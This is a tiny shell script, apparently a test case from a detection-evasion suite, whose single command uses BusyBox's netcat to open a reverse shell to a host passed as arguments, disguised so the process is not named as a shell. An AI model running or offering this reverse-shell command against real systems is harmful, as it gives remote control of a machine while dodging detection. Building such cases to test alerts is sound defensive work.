#!/bin/sh
# @file busybox-own-shell.sh
# @brief The netcat of BusyBox connects and becomes the shell that BusyBox carries inside, so the process is named after BusyBox, or exe where it runs itself again, and never after a shell.
# @author Santiago Caicedo
#
# source: docs/evasion.md, a shell inside a program that is many programs
# mode: reverse-tcp
# needs: busybox
# expect: alert
# severity: high

exec busybox nc "$1" "$2" -e busybox sh
